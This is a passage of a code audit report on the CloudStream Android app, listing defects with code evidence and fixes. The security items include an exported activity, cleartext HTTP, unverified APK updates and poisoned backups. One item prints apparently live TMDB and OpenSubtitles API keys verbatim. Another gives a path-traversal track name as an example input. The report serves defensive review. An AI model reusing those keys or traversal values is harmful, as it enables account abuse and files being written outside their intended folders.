- **Reproduction / Trigger**: Enable Dynamic Range Compression during video playback.
- **Impact Analysis**: High CPU consumption, audio stutter/crackling on lower-end hardware, and battery drain.
- **Recommended Fix**:
  Precalculate a lookup table (LUT) or use a fast polynomial approximation for dB-to-linear conversions.
- **Verification Command / Method**:
  Inspect `DynamicRangeCompressor.kt:166` to verify LUT or fast math optimizations.

---

#### - [ ] [ISSUE-COR-18] SharedPreferences Shallow Clone of Entire Map on getKeys()
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/DataStore.kt:125-129`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `DataStore.kt`, `Context.getKeys(folder: String)` calls `getSharedPrefs().all.keys`. In Android, `SharedPreferences.getAll()` creates a complete shallow copy of the entire preference HashMap on every call, allocating thousands of string objects during frequent lookups.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DataStore.kt:125-129
  fun Context.getKeys(folder: String): List<String> {
      val fixedFolder = folder.trimEnd('/') + "/"
      return this.getSharedPrefs().all.keys.filter { it.startsWith(fixedFolder) }
  }
  ```
- **Reproduction / Trigger**: Perform bulk downloads or query watch history with a large database.
- **Impact Analysis**: Memory churn, frequent GC pauses, and degraded responsiveness.
- **Recommended Fix**:
  Maintain a separate in-memory `Set<String>` index of active keys, or cache the key list with cache invalidation on write.
- **Verification Command / Method**:
  Inspect `DataStore.kt:125` to verify key indexing optimization.

---

#### - [ ] [ISSUE-COR-19] Subtitle Parser Recompiles Regex on Every Subtitle Line Tag
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/CustomSubripParser.kt:124, 258`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `CustomSubripParser.kt`, `tag.matches(SUBRIP_ALIGNMENT_TAG.toRegex())` compiles a new `Regex` object on every parsed HTML-like tag in every subtitle cue.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CustomSubripParser.kt:124, 258
  private const val SUBRIP_ALIGNMENT_TAG = "\\{\\\\an[1-9]\\}"
  ...
  if (tag.matches(SUBRIP_ALIGNMENT_TAG.toRegex()))
  ```
- **Reproduction / Trigger**: Play media with dense SubRip (.srt) subtitles containing formatting tags.
- **Impact Analysis**: Unnecessary object allocations and CPU cycles spent compiling regular expressions in media playback loops.
- **Recommended Fix**:
  Precompile the regex once as a top-level or companion constant:
  ```kotlin
  private val SUBRIP_ALIGNMENT_REGEX = Regex("\\{\\\\an[1-9]\\}")
  ...
  if (SUBRIP_ALIGNMENT_REGEX.matches(tag))
  ```
- **Verification Command / Method**:
  Inspect `CustomSubripParser.kt:124, 258` to verify regex precompilation.

---

#### - [ ] [ISSUE-COR-20] DdosGuardKiller Leaks 403 Response Body Before Bypass Call
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/network/DdosGuardKiller.kt:28-31`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `DdosGuardKiller.kt`, when a 403 status code is encountered, the interceptor calls `bypassDdosGuard(request)` without closing the initial 403 HTTP `response`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DdosGuardKiller.kt:28-31
  val response = chain.proceed(request)
  return@runBlocking if (response.code == 403) {
      bypassDdosGuard(request) // response is never closed!
  } else response
  ```
- **Reproduction / Trigger**: Scrape websites protected by DDoS-Guard.
- **Impact Analysis**: Leaks OkHttp socket connections and response body buffers, leading to connection pool exhaustion.
- **Recommended Fix**:
  Close the initial response before attempting the bypass:
  ```kotlin
  if (response.code == 403) {
      response.close()
      bypassDdosGuard(request)
  } else response
  ```
- **Verification Command / Method**:
  Verify `response.close()` is called in `DdosGuardKiller.kt:29`.

---

#### - [ ] [ISSUE-COR-21] DownloaderTestImpl Leaks OkHttp Response on Read Failure
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/DownloaderTestImpl.kt:38-49`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `DownloaderTestImpl.kt` executes `client.newCall(...).execute()` and accesses `response.body.string()` without a `use` block or try-finally closure. If reading the body throws an `IOException`, the response stream is never closed.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloaderTestImpl.kt:38-49
  val response = client.newCall(requestBuilder.build()).execute()
  val body = response.body
  val responseBodyToReturn: String = body.string()
  ```
- **Reproduction / Trigger**: Execute download tests with interrupted or faulty network connections.
- **Impact Analysis**: Leaked socket descriptors and lingering HTTP connections.
- **Recommended Fix**:
  Enclose response consumption in `response.use { ... }`:
  ```kotlin
  client.newCall(requestBuilder.build()).execute().use { response ->
      return response.body?.string() ?: ""
  }
  ```
- **Verification Command / Method**:
  Inspect `DownloaderTestImpl.kt:38-49` to ensure `use` block is applied.

---

#### - [ ] [ISSUE-COR-22] BaseAdapter Static layoutManagerStates Map Leaks View States Permanently
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/BaseAdapter.kt:188-195, 303`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `BaseAdapter` maintains a static map `val layoutManagerStates = hashMapOf<Int, HashMap<Int, Any?>>()` to preserve RecyclerView scroll positions. Items are added to this map on view binding but are never purged when fragments or activities are destroyed.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BaseAdapter.kt:188-195
  companion object {
      val layoutManagerStates = hashMapOf<Int, HashMap<Int, Any?>>()
  }
  ```
- **Reproduction / Trigger**: Navigate between multiple screens with lists and horizontal carousels across extended app sessions.
- **Impact Analysis**: Unbounded memory growth retaining layout manager parcelable states.
- **Recommended Fix**:
  Clear cache entries when the parent lifecycle is destroyed, or bound the map using an `LruCache`.
- **Verification Command / Method**:
  Inspect `BaseAdapter.kt:188` to verify state eviction logic.

---

#### - [ ] [ISSUE-SEC-08] Exported `DownloadedPlayerActivity` Allows Arbitrary Playback & Watch History Mutation
- **Exact File Path & Line Number(s)**:
  - `app/src/main/AndroidManifest.xml:102-148`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/DownloadedPlayerActivity.kt:80-105`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/OfflinePlaybackHelper.kt:39-58`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: `DownloadedPlayerActivity` is exported with intent filters accepting external intents, but does not validate calling package permissions. External intents with `LINKS_EXTRA`, `ID_EXTRA`, and `POSITION_EXTRA` immediately invoke `DataStoreHelper.setViewPos(id, pos, duration)`, mutating the user's persistent watch history.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // OfflinePlaybackHelper.kt:41-57
  val links = intent.getStringArrayExtra(CloudStreamPackage.LINKS_EXTRA)
      ?.mapNotNull { tryParseJson<CloudStreamPackage.MinimalVideoLink>(it) } ?: emptyList()
  val id = intent.getIntExtra(CloudStreamPackage.ID_EXTRA, -1)
  val pos = intent.getLongExtra(CloudStreamPackage.POSITION_EXTRA, -1L)
  val dur = intent.getLongExtra(CloudStreamPackage.DURATION_EXTRA, -1L)
  if (id != -1 && pos != -1L) {
      val duration = if (dur != -1L) dur else DataStoreHelper.getViewPos(id)?.duration ?: pos
      DataStoreHelper.setViewPos(id, pos, duration)
  }
  ```
- **Reproduction / Trigger**: Any installed application launches `DownloadedPlayerActivity` with crafted extras.
- **Impact Analysis**: Unauthorized manipulation of user watch history, potential forced video playback, and open-redirect to attacker-selected media links.
- **Recommended Fix**:
  Validate intent origins or set `android:exported="false"` unless explicitly intended for external launch, and disallow external intents from mutating internal watch history.
- **Verification Command / Method**:
  Verify intent validation in `OfflinePlaybackHelper.kt:41-57`.

---

#### - [ ] [ISSUE-SEC-09] Hardcoded Production API Keys in Source Code for TMDB & OpenSubtitles
- **Exact File Path & Line Number(s)**:
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/TmdbProvider.kt:67`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/search/SearchSuggestionApi.kt:16`
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/providers/OpenSubtitlesApi.kt:40`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: Production API keys for TMDB and OpenSubtitles are checked into the Git repository as plaintext string constants.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // TmdbProvider.kt:67 & SearchSuggestionApi.kt:16
  private val tmdbApiKey = "e6333b32409e02a4a6eba6fb7ff866bb"
  private const val TMDB_API_KEY = "e6333b32409e02a4a6eba6fb7ff866bb"

  // OpenSubtitlesApi.kt:40
  const val API_KEY = "uyBLgFD17MgrYmA0gSXoKllMJBelOYj2"
  ```
- **Reproduction / Trigger**: Run grep or decompile compiled APKs to extract API keys.
- **Impact Analysis**: API key quota theft, unauthorized usage, and potential account suspension by TMDB or OpenSubtitles.
- **Recommended Fix**:
  Move API keys to Gradle build configuration fields (`BuildConfig.TMDB_API_KEY`) populated from environment variables, and rotate exposed keys.
- **Verification Command / Method**:
  Confirm string literals are removed from `TmdbProvider.kt:67` and `OpenSubtitlesApi.kt:40`.

---

#### - [ ] [ISSUE-SEC-10] Global Cleartext HTTP Traffic Enabled Without Network Security Configuration
- **Exact File Path & Line Number(s)**: `app/src/main/AndroidManifest.xml:91`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: `AndroidManifest.xml` specifies `android:usesCleartextTraffic="true"` globally without a `network_security_config.xml` to restrict plain HTTP to specific trusted domains.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```xml
  <!-- AndroidManifest.xml:91 -->
  android:usesCleartextTraffic="true"
  ```
- **Reproduction / Trigger**: Connect to network and observe unencrypted HTTP traffic.
- **Impact Analysis**: Eavesdropping and traffic manipulation for all general app communications on insecure networks.
- **Recommended Fix**:
  Create `res/xml/network_security_config.xml` setting `cleartextTrafficPermitted="false"` by default, whitelisting only legacy extractor domains that strictly require HTTP.
- **Verification Command / Method**:
  Inspect `AndroidManifest.xml:91` and verify presence of `network_security_config`.

---

#### - [ ] [ISSUE-SEC-11] In-App Updater Installs Unverified APKs Without Signature or Checksum Verification
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/InAppUpdater.kt:201-208, 217-229`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: When `InAppUpdater` downloads an update APK from GitHub releases, it immediately launches the package installer via `openApk(...)` without checking the SHA-256 hash or validating that the signing certificate matches the currently running APK.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // InAppUpdater.kt:204-208
  updateLock.withLock {
      sink.writeAll(app.get(url).body.source())
      sink.close()
      openApk(this, Uri.fromFile(downloadedFile))
  }
  ```
- **Reproduction / Trigger**: Trigger an app update.
- **Impact Analysis**: If GitHub release assets or the download connection are compromised, the user can be prompted to install a rogue APK.
- **Recommended Fix**:
  Inspect downloaded APK signatures with `PackageManager.getPackageArchiveInfo(...)` and verify certificate fingerprints match the running application before invoking the package installer.
- **Verification Command / Method**:
  Inspect `InAppUpdater.kt:204-208` to verify signature validation.

---

#### - [ ] [ISSUE-SEC-12] Unsanitized Subtitle Track Filename Concatenation in Downloader
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadUtils.kt:106-107`
  - `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:1029, 1489-1491`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: While `fileName` is sanitized, `link.name` (provided by third-party subtitle providers) is concatenated directly into `"$fileName ${link.name}"`. In `DownloadManager.kt:1490`, `subDir.createFileOrThrow(displayName)` is called with this unsanitized string.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadUtils.kt:106
  VideoDownloadManager.downloadThing(
      context ?: return@ioSafe,
      link,
      "$fileName ${link.name}", // link.name is NOT sanitized!
      folder,
      ...
  )
  ```
- **Reproduction / Trigger**: A remote subtitle provider returns a track name containing path traversal sequences (e.g. `../../subtitle.srt`).
- **Impact Analysis**: Subtitle files can be written outside designated download directories.
- **Recommended Fix**:
  Sanitize the full combined string via `sanitizeFilename("$fileName ${link.name}")` before passing to `downloadThing`.
- **Verification Command / Method**:
  Verify sanitization call in `DownloadUtils.kt:106`.

---

#### - [ ] [ISSUE-SEC-13] OkHttp Thread Starvation & UI Deadlock in Cloudflare & DDoS-Guard `runBlocking` Interceptors
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/network/CloudflareKiller.kt:55-78`
  - `app/src/main/java/com/lagradost/cloudstream3/network/DdosGuardKiller.kt:24-32`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: OkHttp executes network interceptors synchronously. Wrapping long-running WebView challenge solvers (which can take up to 60 seconds with `delay(100L)`) in `runBlocking` inside `intercept` blocks OkHttp dispatcher threads and can deadlock if called from or awaited on the UI thread.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CloudflareKiller.kt:55
  override fun intercept(chain: Interceptor.Chain): Response = runBlocking {
  // DdosGuardKiller.kt:24
  override fun intercept(chain: Interceptor.Chain): Response = runBlocking {
  ```
- **Reproduction / Trigger**: Trigger concurrent requests to sites protected by Cloudflare/DDoS-Guard challenges.
- **Impact Analysis**: Saturated OkHttp dispatcher thread pool, application freezing, and ANR crashes.
- **Recommended Fix**:
  Solve challenges asynchronously prior to network requests, or execute challenge resolvers on a dedicated background thread pool.
- **Verification Command / Method**:
  Inspect `CloudflareKiller.kt:55` and `DdosGuardKiller.kt:24`.

---

#### - [ ] [ISSUE-SEC-14] Plaintext DNS Query Leakage to Local ISP in Default "Smart Auto-DNS" Mode
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/network/DohProviders.kt:46-63, 81-91`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: In `AutoFallbackDns`, `Dns.SYSTEM.lookup` is executed first. Because `addSmartAutoDns()` is CloudStream's default fallback in `RequestsHelper.kt:87`, all DNS queries are transmitted unencrypted over UDP port 53 to the local ISP's DNS servers. DoH is only queried if the local ISP returns a resolution failure.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DohProviders.kt:50-52
  val addresses = Dns.SYSTEM.lookup(hostname)
  if (addresses.isNotEmpty()) addresses else dohDns.lookup(hostname)
  ```
- **Reproduction / Trigger**: Perform streaming searches and playback with default network settings.
- **Impact Analysis**: Complete leakage of domain browsing history to local network operators and ISPs; DNS hijacking if ISPs return redirect IPs instead of throwing `UnknownHostException`.
- **Recommended Fix**:
  Invert priority: query DoH first, falling back to system DNS only if DoH fails.
- **Verification Command / Method**:
  Inspect `DohProviders.kt:50` to confirm DoH resolution precedes system lookup.

---

### Section 3.4: Low Severity Issues

#### - [ ] [ISSUE-BLD-07] Trailing Colons in Dokka Project Dependency Declarations
- **Exact File Path & Line Number(s)**: `docs/build.gradle.kts:7-8`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: In `docs/build.gradle.kts`, project dependency notations contain trailing colons (`dokka(project(":app:"))`, `dokka(project(":library:"))`). While currently accepted by Gradle, this non-standard syntax violates Gradle path conventions and risks breaking future plugin upgrades.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // docs/build.gradle.kts:7-8
  dependencies {
      dokka(project(":app:"))
      dokka(project(":library:"))
  }
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat docs:dokkaGeneratePublicationHtml`.
- **Impact Analysis**: Syntactic defect risking build failures in future Gradle releases.
- **Recommended Fix**:
  Remove trailing colons:
  ```kotlin
  dependencies {
      dokka(project(":app"))
      dokka(project(":library"))
  }
  ```
- **Verification Command / Method**:
  Verify `docs/build.gradle.kts:7-8`.

---

#### - [ ] [ISSUE-BLD-08] Deprecated Object `SettingsProvidersScreen` Leaking Into Common Code
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsProvidersScreen.kt:20-25`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsGeneralScreen.kt:30`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsProviders2.kt:7`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/extensions/ExtensionsScreen.kt:114`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: `TvType.toStringRes()` was embedded inside `object SettingsProvidersScreen`, which itself was marked `@Deprecated`. Importing `toStringRes()` causes compiler deprecation warnings across `SettingsGeneralScreen.kt`, `SettingsProviders2.kt`, and `ExtensionsScreen.kt`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```
  w: .../SettingsGeneralScreen.kt:30:8 'object SettingsProvidersScreen : SearchableSettings' is deprecated. This setting was merged into other places.
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat compileStableDebugKotlin`.
- **Impact Analysis**: Clutters build logs with avoidable deprecation warnings.
- **Recommended Fix**:
  Move `fun TvType.toStringRes()` to a top-level function in a shared UI utility file.
- **Verification Command / Method**:
  Run `.\gradlew.bat compileStableDebugKotlin` and verify warnings are eliminated.

---

#### - [ ] [ISSUE-BLD-09] Unhandled Network / JSON Failure in Locales Automation Script
- **Exact File Path & Line Number(s)**: `.github/locales.py:14`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: `.github/locales.py` fetches ISO mapping data via `requests.get(ISO_MAP_URL, timeout=300).json()` without exception handling or response status code verification.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```python
  # .github/locales.py:14
  iso_map = requests.get(ISO_MAP_URL, timeout=300).json()
  ```
- **Reproduction / Trigger**: Run `.github/workflows/update_locales.yml` when GitHub or the raw URL endpoint returns HTTP 429 or 502.
- **Impact Analysis**: Python script crashes, aborting the automated locale sync workflow.
- **Recommended Fix**:
  Wrap `requests.get` in a try-except block with fallback to local cached language definitions.
- **Verification Command / Method**:
  Inspect `.github/locales.py:14` for exception handling.

---

#### - [ ] [ISSUE-BLD-10] Target / Compile SDK Discrepancy & Android Lint Warning
- **Exact File Path & Line Number(s)**:
  - `gradle/libs.versions.toml:68-69`
  - `app/build.gradle.kts:108`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: `libs.versions.toml` declares `compileSdk = "37"` and `targetSdk = "36"`. Android SDK 37 is an unreleased preview SDK, and Android Lint flags an `OldTargetApi` warning on `targetSdk = 36`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```toml
  # gradle/libs.versions.toml:68-69
  compileSdk = "37"
  targetSdk = "36"
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat lint`.
- **Impact Analysis**: Lint warning noise and potential CI emulator initialization failures on unreleased API levels.
- **Recommended Fix**:
  Align `compileSdk` and `targetSdk` to current stable platform releases (e.g. 35 or 36).
- **Verification Command / Method**:
  Inspect `gradle/libs.versions.toml:68-69`.

---

#### - [ ] [ISSUE-COR-23] PackageInstaller Passes -1 Bytes to Progress Callback on EOF
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/PackageInstaller.kt:101-107`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Low**
- **Description**: In `PackageInstaller.kt`, `inputStream.read(buffer)` returns `-1` when the end of stream is reached. The code invokes `installProgress.invoke(bytesRead)` before checking whether `bytesRead >= 0`, passing `-1` to the progress callback.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PackageInstaller.kt:101-107
  var bytesRead = inputStream.read(buffer)
  while (bytesRead >= 0) {
      outputStream.write(buffer, 0, bytesRead)
      bytesRead = inputStream.read(buffer)
      installProgress.invoke(bytesRead) // Invoked with -1 on EOF!
  }
  ```
- **Reproduction / Trigger**: Install an update or extension APK.
- **Impact Analysis**: May cause progress bar UI glitches or negative progress percentage calculations.
- **Recommended Fix**:
  Only invoke `installProgress` when `bytesRead > 0`:
  ```kotlin
  while (bytesRead >= 0) {
      outputStream.write(buffer, 0, bytesRead)
      bytesRead = inputStream.read(buffer)
      if (bytesRead > 0) installProgress.invoke(bytesRead)
  }
  ```
- **Verification Command / Method**:
  Inspect `PackageInstaller.kt:106`.

---

#### - [ ] [ISSUE-COR-24] CloudStreamApp ExceptionHandler Infinite Crash-Restart Loop
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/CloudStreamApp.kt:80-88, 62-67`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Low**
- **Description**: `CloudStreamApp.kt` sets an uncaught exception handler that creates a restart task via `Intent.makeRestartActivityTask(comp)` and exits. If a fatal crash occurs during application startup (e.g. static initialization error), the app restarts instantly in an infinite crash loop.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CloudStreamApp.kt:80-88
  ExceptionHandler(filesDir.resolve("last_error")) {
      val launchIntent = ctx.packageManager.getLaunchIntentForPackage(ctx.packageName)
      launchIntent?.component?.let { comp ->
          ctx.startActivity(Intent.makeRestartActivityTask(comp))
      }
  }
  ...
  onError()
  exitProcess(1)
  ```
- **Reproduction / Trigger**: Trigger an uncaught exception during `Application.onCreate()`.
- **Impact Analysis**: Device battery drain and user inability to open the app or access settings to clear cache.
- **Recommended Fix**:
  Track crash frequency using a timestamp threshold in `last_error`. If the last crash occurred less than 10 seconds ago, do not automatically restart.
- **Verification Command / Method**:
  Verify crash throttling logic in `CloudStreamApp.kt:80-88`.

---

#### - [ ] [ISSUE-SEC-15] Unhandled JSON/HTTP Parsing Crashes and Scraper NPEs
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/InAppUpdater.kt:159-161, 175`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/UnshortenUrl.kt:70, 144`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/ContentXExtractor.kt:18, 36`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Low**
- **Description**: Parsers and scrapers perform raw non-null assertions (`!!`) on remote DOM queries and deserialize JSON without checking HTTP status codes (e.g., GitHub rate limits returning 403 HTML/JSON).
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // InAppUpdater.kt:159
  val response = parseJson<Array<GithubRelease>>(app.get(releaseUrl, headers = headers).text).toList()

  // UnshortenUrl.kt:70
  val ysmm = Regex("""var ysmm =.*;?""").find(html)!!.value
  ```
- **Reproduction / Trigger**: Check for updates when rate-limited, or extract links when DOM changes.
- **Impact Analysis**: Scraper crashes, coroutine cancellation, and broken update notifications.
- **Recommended Fix**:
  Check `response.isSuccessful` and replace `!!` assertions with safe navigation (`?.`) and fallback handling.
- **Verification Command / Method**:
  Inspect `InAppUpdater.kt:159` and `UnshortenUrl.kt:70`.

---

#### - [ ] [ISSUE-SEC-16] Involuntary Repository Injection via Poisoned Backup Files
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:56-114`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Low**
- **Description**: `BackupUtils.nonTransferableKeys` omits `REPOSITORIES_KEY`. If a user restores a shared backup file from an untrusted source, the backup can silently register arbitrary third-party plugin repositories in `DataStore`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BackupUtils.kt:56-65
  private val nonTransferableKeys = listOf(
      // REPOSITORIES_KEY is omitted!
  )
  ```
- **Reproduction / Trigger**: Import a `backup.json` containing a malicious repository entry.
- **Impact Analysis**: Unintended third-party repository registration leading to automatic plugin execution.
- **Recommended Fix**:
  Add `REPOSITORIES_KEY` to `nonTransferableKeys`, or display a repository approval dialog before restoring.
- **Verification Command / Method**:
  Inspect `BackupUtils.kt:56` to confirm `REPOSITORIES_KEY` exclusion or validation.

---

#### - [ ] [ISSUE-SEC-17] Release APK Disables R8 Minification and Code Shrinking
- **Exact File Path & Line Number(s)**: `app/build.gradle.kts:148-149`, `proguard-rules.pro`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Low**
- **Description**: Minification and resource shrinking are disabled in the release build type (`isMinifyEnabled = false`, `isShrinkResources = false`), resulting in an unoptimized 72MB APK with unobfuscated internal class and method names.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/build.gradle.kts:148-149
  isMinifyEnabled = false
  isShrinkResources = false
  ```
- **Reproduction / Trigger**: Build a release APK (`assemblePrereleaseRelease`).
- **Impact Analysis**: Inflated APK size and lack of code protection.
- **Recommended Fix**:
  Enable R8 minification (`isMinifyEnabled = true`, `isShrinkResources = true`) with proper keep rules for plugin APIs in `proguard-rules.pro`.
- **Verification Command / Method**:
  Inspect `app/build.gradle.kts:148-149`.

---

## 4. Verification & Testing Commands Matrix

Engineers addressing issues from this audit report can independently verify each defect and its remediation using the following verified project commands:

| Verification Target | Command (Run from project root) | Expected Output / Condition |
|---|---|---|
| **JVM Metaspace & Full Build** | `.\gradlew.bat makeJar` | Must complete without Metaspace OOM daemon warnings. |
| **Library Android Lint** | `.\gradlew.bat :library:lintAndroidMain` | Must pass with 0 errors (resolving `NewApi` on `didCrash()`). |
| **App Android Lint** | `.\gradlew.bat :app:lintPrereleaseDebug` | Must pass with 0 errors (resolving `StringFormatInvalid`). |
| **All Unit Tests** | `.\gradlew.bat test` | All unit tests pass across `app`, `library`, `shared`. |
| **Desktop Multiplatform Compilation** | `.\gradlew.bat desktopApp:compileKotlinJvm` | Must pass without Skiko version divergence warnings. |
| **Dokka Documentation Generation** | `.\gradlew.bat docs:dokkaGeneratePublicationHtml` | HTML documentation generates cleanly without path warnings. |
| **CI Workflow Action Version Sanity** | `git grep "uses: actions/" .github/workflows/` | No references to fictitious tags (`@v5`, `@v6`, `@v7`, `@v9`). |
| **Global SSL Bypass Remediation** | `git grep -n "setDefaultSSLSocketFactory" app/` | Zero occurrences of global JVM TLS mutations. |
| **WebView SSL Override Remediation** | `git grep -n "handler?.proceed()" library/` | Zero occurrences of unconditional certificate bypass. |
| **Biometric Bypass Remediation** | Inspect `AccountSelectActivity2.kt:99-146` | Biometric check must precede `navigateToMainActivity()`. |